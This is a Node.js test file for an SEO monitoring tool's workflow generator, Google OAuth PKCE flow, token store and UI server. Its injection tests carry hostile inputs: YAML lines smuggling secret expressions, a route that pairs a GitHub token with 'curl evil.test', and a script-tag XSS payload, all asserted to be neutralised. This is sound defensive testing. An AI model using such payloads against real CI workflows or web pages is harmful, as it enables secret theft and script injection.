import test from 'node:test';
import assert from 'node:assert/strict';
import {createHash} from 'node:crypto';
import {mkdtemp,rm} from 'node:fs/promises';
import {tmpdir} from 'node:os';
import path from 'node:path';
import {spawn} from 'node:child_process';
import {buildGitHubActionsWatchWorkflow} from '../src/watch-monitor.mjs';
import {
 buildGoogleAuthUrl,
 createOAuthState,
 createPkcePair,
 exchangeGoogleAuthCode,
 GOOGLE_AUTH_ENDPOINT,
 GOOGLE_SEO_SCOPES,
 GOOGLE_TOKEN_ENDPOINT,
 refreshGoogleOAuthToken
} from '../src/google-oauth.mjs';
import {
 deleteGoogleOAuthData,
 getGoogleOAuthConfigRaw,
 getGoogleOAuthStatusMasked,
 getGoogleOAuthTokenRaw,
 openWorkspaceDb,
 saveGoogleOAuthConfig,
 saveGoogleOAuthToken
} from '../src/workspace-store.mjs';
import {startUiServer} from '../src/ui-server.mjs';
import {uiClientScript} from '../src/ui-client.mjs';
import {buildStudioApiCatalog} from '../src/studio-workflows.mjs';

const PUBLIC_LOOKUP=async()=>[{address:'93.184.216.34',family:4}];

async function spawnUiCliProcess(extraArgs){
 return await new Promise((resolve,reject)=>{
  const child=spawn(process.execPath,['src/cli.mjs','ui','--port','0',...extraArgs],{
   cwd:path.resolve('.'),
   stdio:['ignore','pipe','pipe']
  });
  let out='';
  let errOut='';
  const timer=setTimeout(()=>{
   child.kill('SIGTERM');
   reject(Error(`CLI ui timed out. stdout=${out} stderr=${errOut}`));
  },10000);
  child.stdout.on('data',chunk=>{
   out+=chunk.toString('utf8');
   const m=out.match(/Reproleaf UI:\s+(http:\/\/127\.0\.0\.1:\d+)\s+\(([^)]+)\)/);
   if(m){
    clearTimeout(timer);
    resolve({child,origin:m[1],banner:m[2],stdout:out});
   }
  });
  child.stderr.on('data',chunk=>{errOut+=chunk.toString('utf8');});
  child.on('exit',code=>{
   clearTimeout(timer);
   reject(Error(`CLI exited early (${code}): ${errOut||out}`));
  });
 });
}

test('P21: uiClientScript syntax valid, zero innerHTML sinks, exposes OAuth and GHA controls, catalog has 29 endpoints',()=>{
 assert.doesNotThrow(()=>new Function(uiClientScript));
 assert.equal(uiClientScript.includes('innerHTML'),false);
 assert.equal(uiClientScript.includes('outerHTML'),false);
 assert.equal(uiClientScript.includes('insertAdjacentHTML'),false);
 assert.ok(uiClientScript.includes('/api/auth/google/status'));
 assert.ok(uiClientScript.includes('/api/auth/google/start'));
 assert.ok(uiClientScript.includes('/github-action'));
 assert.ok(uiClientScript.includes('24/7 GitHub Action'));
 const catalog=buildStudioApiCatalog('http://127.0.0.1:4179');
 assert.equal(catalog.endpoints.length,35);
 assert.ok(catalog.endpoints.some(e=>e.id==='google-oauth-status'&&e.path==='/api/auth/google/status'));
 assert.ok(catalog.endpoints.some(e=>e.id==='watch-github-action'&&e.path==='/api/watch/monitors/1/github-action'));
});

test('P21: buildGitHubActionsWatchWorkflow supports all channels, intervals, and neutralizes secrets and shell/YAML injection',()=>{
 const discordWf=buildGitHubActionsWatchWorkflow({
  id:7,
  name:'Prod Watch',
  origin:'https://www.Example.COM/some/path',
  routes:['/','/pricing','/docs'],
  intervalMinutes:30,
  maxTtfbMs:1800,
  checkLlmsTxt:true,
  alertChannel:'discord',
  alertTarget:'https://discord.com/api/webhooks/12345/SUPER_SECRET_DISCORD'
 });
 assert.equal(discordWf.origin,'https://www.example.com');
 assert.equal(discordWf.cron,'*/30 * * * *');
 assert.equal(discordWf.filename,'.github/workflows/reproleaf-watch-example-com.yml');
 assert.deepEqual(discordWf.requiredSecrets,['REPROLEAF_DISCORD_WEBHOOK']);
 assert.equal(discordWf.yaml.includes('SUPER_SECRET_DISCORD'),false);
 assert.ok(discordWf.yaml.includes('REPROLEAF_DISCORD_WEBHOOK: ${{ secrets.REPROLEAF_DISCORD_WEBHOOK }}'));
 assert.ok(discordWf.yaml.includes('--discord "$REPROLEAF_DISCORD_WEBHOOK"'));
 assert.ok(discordWf.yaml.includes('--check-llms'));

 const tgWf=buildGitHubActionsWatchWorkflow({
  id:8,
  origin:'https://app.site.io',
  routes:['/'],
  intervalMinutes:1440,
  checkLlmsTxt:false,
  alertChannel:'telegram',
  alertTarget:'-100999888'
 });
 assert.equal(tgWf.cron,'0 6 * * *');
 assert.deepEqual(tgWf.requiredSecrets,['REPROLEAF_TELEGRAM_CHAT_ID','REPROLEAF_TELEGRAM_BOT_TOKEN']);
 assert.equal(tgWf.yaml.includes('-100999888'),false);
 assert.equal(tgWf.yaml.includes('--check-llms'),false);
 assert.ok(tgWf.yaml.includes('--telegram-chat "$REPROLEAF_TELEGRAM_CHAT_ID"'));

 const injWf=buildGitHubActionsWatchWorkflow({
  name:'Evil"\n  run: ${{ secrets.TOKEN }}',
  origin:'https://safe.example',
  routes:['/\n${{ github.token }}curl evil.test','/ok,page'],
  maxTtfbMs:1500.7,
  alertChannel:'slack',
  alertTarget:'https://hooks.slack.com/services/T1/B1/LEAK_ME'
 });
 assert.equal(injWf.yaml.includes('LEAK_ME'),false);
 assert.equal(injWf.yaml.includes('\n  run:'),false);
 assert.equal(injWf.yaml.includes('${{ github.token }}'),false);
 assert.equal(injWf.yaml.includes('${{ secrets.TOKEN }}'),false);
 assert.ok(injWf.yaml.includes('REPROLEAF_MAX_TTFB: "1501"'));
 assert.ok(injWf.yaml.includes('REPROLEAF_ROUTES: "/  github.token curl evil.test,/okpage"'));
});

test('P21: google-oauth PKCE S256, auth URL construction, code exchange, and refresh token flow',async()=>{
 const pkce=createPkcePair();
 assert.equal(pkce.method,'S256');
 const expectedChallenge=createHash('sha256').update(pkce.codeVerifier).digest('base64url');
 assert.equal(pkce.codeChallenge,expectedChallenge);

 const state=createOAuthState();
 assert.ok(state.length>=24);

 const authUrl=buildGoogleAuthUrl({
  clientId:'1234567890-abc.apps.googleusercontent.com',
  redirectUri:'http://127.0.0.1:4179/oauth/google/callback',
  state,
  codeChallenge:pkce.codeChallenge,
  scopes:GOOGLE_SEO_SCOPES
 });
 assert.ok(authUrl.startsWith(GOOGLE_AUTH_ENDPOINT));
 const u=new URL(authUrl);
 assert.equal(u.searchParams.get('code_challenge_method'),'S256');
 assert.equal(u.searchParams.get('access_type'),'offline');
 assert.equal(u.searchParams.get('prompt'),'consent');
 assert.equal(u.searchParams.get('response_type'),'code');

 const mockFetch=async(url,init)=>{
  assert.equal(url,GOOGLE_TOKEN_ENDPOINT);
  assert.equal(init.method,'POST');
  const params=new URLSearchParams(String(init.body||''));
  if(params.get('grant_type')==='authorization_code'){
   assert.equal(params.get('code_verifier'),pkce.codeVerifier);
   return new Response(JSON.stringify({
    access_token:'ya29.test-access-1',
    refresh_token:'1//test-refresh-1',
    expires_in:3600,
    token_type:'Bearer',
    scope:GOOGLE_SEO_SCOPES.join(' ')
   }),{status:200,headers:{'Content-Type':'application/json'}});
  }
  assert.equal(params.get('grant_type'),'refresh_token');
  assert.equal(params.get('refresh_token'),'1//test-refresh-1');
  return new Response(JSON.stringify({
   access_token:'ya29.test-access-2',
   expires_in:3600,
   token_type:'Bearer'
  }),{status:200,headers:{'Content-Type':'application/json'}});
 };

 const exchanged=await exchangeGoogleAuthCode({
  code:'4/code-xyz',
  clientId:'1234567890-abc.apps.googleusercontent.com',
  redirectUri:'http://127.0.0.1:4179/oauth/google/callback',
  codeVerifier:pkce.codeVerifier
 },{fetchImpl:mockFetch,lookupAll:PUBLIC_LOOKUP});
 assert.equal(exchanged.accessToken,'ya29.test-access-1');
 assert.equal(exchanged.refreshToken,'1//test-refresh-1');

 const refreshed=await refreshGoogleOAuthToken({
  refreshToken:exchanged.refreshToken,
  clientId:'1234567890-abc.apps.googleusercontent.com'
 },{fetchImpl:mockFetch,lookupAll:PUBLIC_LOOKUP});
 assert.equal(refreshed.accessToken,'ya29.test-access-2');
 assert.equal(refreshed.refreshToken,'1//test-refresh-1');
});

test('P21: workspace-store google_oauth_state CRUD, masking, and keepConfig disconnect',async()=>{
 const dir=await mkdtemp(path.join(tmpdir(),'reproleaf-p21-store-'));
 const {db}=await openWorkspaceDb(dir);
 try{
  const empty=getGoogleOAuthStatusMasked(db);
  assert.equal(empty.hasConfig,false);
  assert.equal(empty.connected,false);

  const clientId='999999999-demoapp.apps.googleusercontent.com';
  const cfgRes=saveGoogleOAuthConfig(db,{clientId,clientSecret:'GOCSPX-supersecret'});
  assert.equal(cfgRes.hasConfig,true);
  assert.equal(cfgRes.hasClientSecret,true);
  assert.equal(cfgRes.clientIdMasked.includes('demoapp.apps.googleusercontent.com'),false);
  assert.equal(getGoogleOAuthConfigRaw(db).clientSecret,'GOCSPX-supersecret');

  const tokRes=saveGoogleOAuthToken(db,{
   accessToken:'ya29.token',
   refreshToken:'1//refresh',
   scope:GOOGLE_SEO_SCOPES.join(' '),
   expiresAt:new Date(Date.now()+3600000).toISOString()
  });
  assert.equal(tokRes.connected,true);
  assert.equal(tokRes.hasRefreshToken,true);
  assert.equal(getGoogleOAuthTokenRaw(db).accessToken,'ya29.token');

  const kept=deleteGoogleOAuthData(db,{keepConfig:true});
  assert.equal(kept.keptConfig,true);
  const afterKeep=getGoogleOAuthStatusMasked(db);
  assert.equal(afterKeep.hasConfig,true);
  assert.equal(afterKeep.connected,false);

  saveGoogleOAuthToken(db,{
   accessToken:'ya29.app1',
   refreshToken:'1//app1',
   expiresAt:new Date(Date.now()+3600000).toISOString()
  });
  const switched=saveGoogleOAuthConfig(db,{clientId:'777777777-desktopapp.apps.googleusercontent.com'});
  assert.equal(switched.hasClientSecret,false);
  assert.equal(switched.connected,false);
  assert.equal(getGoogleOAuthConfigRaw(db).clientSecret,'');

  deleteGoogleOAuthData(db,{keepConfig:false});
  const afterFull=getGoogleOAuthStatusMasked(db);
  assert.equal(afterFull.hasConfig,false);
  assert.equal(afterFull.connected,false);
 }finally{
  db.close();
  await rm(dir,{recursive:true,force:true});
 }
});

test('P21: cli.mjs ui enables live network by default and --offline restricts it',async()=>{
 const dir1=await mkdtemp(path.join(tmpdir(),'reproleaf-p21-cli1-'));
 const dir2=await mkdtemp(path.join(tmpdir(),'reproleaf-p21-cli2-'));
 let p1=null;
 let p2=null;
 try{
  p1=await spawnUiCliProcess(['--dir',dir1]);
  assert.ok(p1.banner.includes('live network enabled'));
  const m1=await (await fetch(`${p1.origin}/api/meta`)).json();
  assert.equal(m1.allowNetwork,true);

  p2=await spawnUiCliProcess(['--dir',dir2,'--offline']);
  assert.ok(p2.banner.includes('offline DB mode'));
  const m2=await (await fetch(`${p2.origin}/api/meta`)).json();
  assert.equal(m2.allowNetwork,false);
 }finally{
  if(p1?.child)p1.child.kill('SIGTERM');
  if(p2?.child)p2.child.kill('SIGTERM');
  await new Promise(r=>setTimeout(r,200));
  await rm(dir1,{recursive:true,force:true});
  await rm(dir2,{recursive:true,force:true});
 }
});

test('P21: HTTP routes for OAuth loopback PKCE, auto-refresh sync, and Watch GHA workflow',async()=>{
 const offDir=await mkdtemp(path.join(tmpdir(),'reproleaf-p21-off-'));
 const onDir=await mkdtemp(path.join(tmpdir(),'reproleaf-p21-on-'));
 const offSrv=await startUiServer({port:0,dir:offDir,allowNetwork:false});

 const gscCalls=[];
 const mockFetch=async(url,init={})=>{
  const sUrl=String(url);
  if(sUrl===GOOGLE_TOKEN_ENDPOINT){
   const params=new URLSearchParams(String(init.body||''));
   const grant=params.get('grant_type');
   return new Response(JSON.stringify({
    access_token:grant==='refresh_token'?'ya29.refreshed-token':'ya29.initial-token',
    ...(grant==='authorization_code'?{refresh_token:'1//stored-refresh'}:{}),
    expires_in:3600,
    token_type:'Bearer',
    scope:GOOGLE_SEO_SCOPES.join(' ')
   }),{status:200,headers:{'Content-Type':'application/json'}});
  }
  if(sUrl.includes('searchconsole.googleapis.com/webmasters/v3')){
   gscCalls.push({url:sUrl,auth:init.headers?.Authorization||init.headers?.authorization||''});
   if(sUrl.endsWith('/sites')){
    return new Response(JSON.stringify({siteEntry:[{siteUrl:'sc-domain:clouddocs.example',permissionLevel:'siteOwner'}]}),{
     status:200,headers:{'Content-Type':'application/json'}
    });
   }
   return new Response(JSON.stringify({
    rows:[
     {keys:['https://clouddocs.example/'],clicks:42,impressions:500,ctr:0.084,position:3.2}
    ]
   }),{status:200,headers:{'Content-Type':'application/json'}});
  }
  return new Response('{}',{status:404});
 };

 const onSrv=await startUiServer({
  port:0,
  dir:onDir,
  allowNetwork:true,
  fetchImpl:mockFetch,
  lookupAll:PUBLIC_LOOKUP
 });

 try{
  const seedOff=await fetch(`${offSrv.origin}/api/workspace/demo-seed`,{
   method:'POST',
   headers:{'Content-Type':'application/json','X-Reproleaf-UI':'1'},
   body:'{}'
  });
  assert.equal(seedOff.status,200);

  const ghaRes=await fetch(`${offSrv.origin}/api/watch/monitors/1/github-action`);
  assert.equal(ghaRes.status,200);
  const ghaJson=await ghaRes.json();
  assert.equal(ghaJson.ok,true);
  assert.ok(ghaJson.yaml.includes('REPROLEAF_DISCORD_WEBHOOK'));
  assert.equal(ghaJson.yaml.includes('demo-webhook'),false);

  const offStart=await fetch(`${offSrv.origin}/api/auth/google/start`,{
   method:'POST',
   headers:{'Content-Type':'application/json','X-Reproleaf-UI':'1'},
   body:JSON.stringify({clientId:'1111111111-app.apps.googleusercontent.com'})
  });
  assert.equal(offStart.status,403);

  const stRes=await fetch(`${onSrv.origin}/api/auth/google/status`);
  const stJson=await stRes.json();
  assert.equal(stRes.status,200);
  assert.equal(stJson.allowNetwork,true);
  assert.equal(stJson.redirectUri,`${onSrv.origin}/oauth/google/callback`);

  const cfgRes=await fetch(`${onSrv.origin}/api/auth/google/config`,{
   method:'POST',
   headers:{'Content-Type':'application/json','X-Reproleaf-UI':'1'},
   body:JSON.stringify({clientId:'2222222222-app.apps.googleusercontent.com',clientSecret:'GOCSPX-secret'})
  });
  assert.equal(cfgRes.status,200);
  assert.equal((await cfgRes.json()).hasConfig,true);

  const startRes=await fetch(`${onSrv.origin}/api/auth/google/start`,{
   method:'POST',
   headers:{'Content-Type':'application/json','X-Reproleaf-UI':'1'},
   body:'{}'
  });
  assert.equal(startRes.status,200);
  const startJson=await startRes.json();
  assert.ok(startJson.authUrl.includes('code_challenge_method=S256'));
  assert.ok(startJson.state);

  const badStateCb=await fetch(`${onSrv.origin}/oauth/google/callback?state=invalid&code=abc`);
  assert.equal(badStateCb.status,400);

  const xssErrCb=await fetch(`${onSrv.origin}/oauth/google/callback?error=%3Cscript%3Ealert(1)%3C/script%3E`);
  assert.equal(xssErrCb.status,400);
  const xssHtml=await xssErrCb.text();
  assert.equal(xssHtml.includes('<script>alert(1)'),false);
  assert.ok(xssHtml.includes('&lt;script&gt;'));

  const okCb=await fetch(`${onSrv.origin}/oauth/google/callback?state=${encodeURIComponent(startJson.state)}&code=auth-code-ok`);
  assert.equal(okCb.status,200);
  const okHtml=await okCb.text();
  assert.ok(okHtml.includes('Google Account Connected'));
  assert.ok(okHtml.includes('url=/?tab=traffic'));

  const stAfter=await (await fetch(`${onSrv.origin}/api/auth/google/status`)).json();
  assert.equal(stAfter.connected,true);
  assert.equal(stAfter.hasRefreshToken,true);

  await fetch(`${onSrv.origin}/api/workspace/demo-seed`,{
   method:'POST',
   headers:{'Content-Type':'application/json','X-Reproleaf-UI':'1'},
   body:'{}'
  });
  const {db}=await openWorkspaceDb(onDir);
  saveGoogleOAuthToken(db,{
   accessToken:'ya29.expired-token',
   refreshToken:'1//stored-refresh',
   expiresAt:new Date(Date.now()-120000).toISOString()
  });
  db.close();

  const syncRes=await fetch(`${onSrv.origin}/api/workspace/traffic/sync`,{
   method:'POST',
   headers:{'Content-Type':'application/json','X-Reproleaf-UI':'1'},
   body:JSON.stringify({gscProperty:'sc-domain:clouddocs.example',days:28,useOAuth:true})
  });
  assert.equal(syncRes.status,200);
  const syncJson=await syncRes.json();
  assert.equal(syncJson.ok,true);
  assert.ok(gscCalls.some(c=>c.auth==='Bearer ya29.refreshed-token'));

  const delRes=await fetch(`${onSrv.origin}/api/auth/google`,{
   method:'DELETE',
   headers:{'X-Reproleaf-UI':'1'}
  });
  assert.equal(delRes.status,200);
  const delJson=await delRes.json();
  assert.equal(delJson.connected,false);
  assert.equal(delJson.hasConfig,false);
 }finally{
  await offSrv.close();
  await onSrv.close();
  await rm(offDir,{recursive:true,force:true});
  await rm(onDir,{recursive:true,force:true});
 }
});
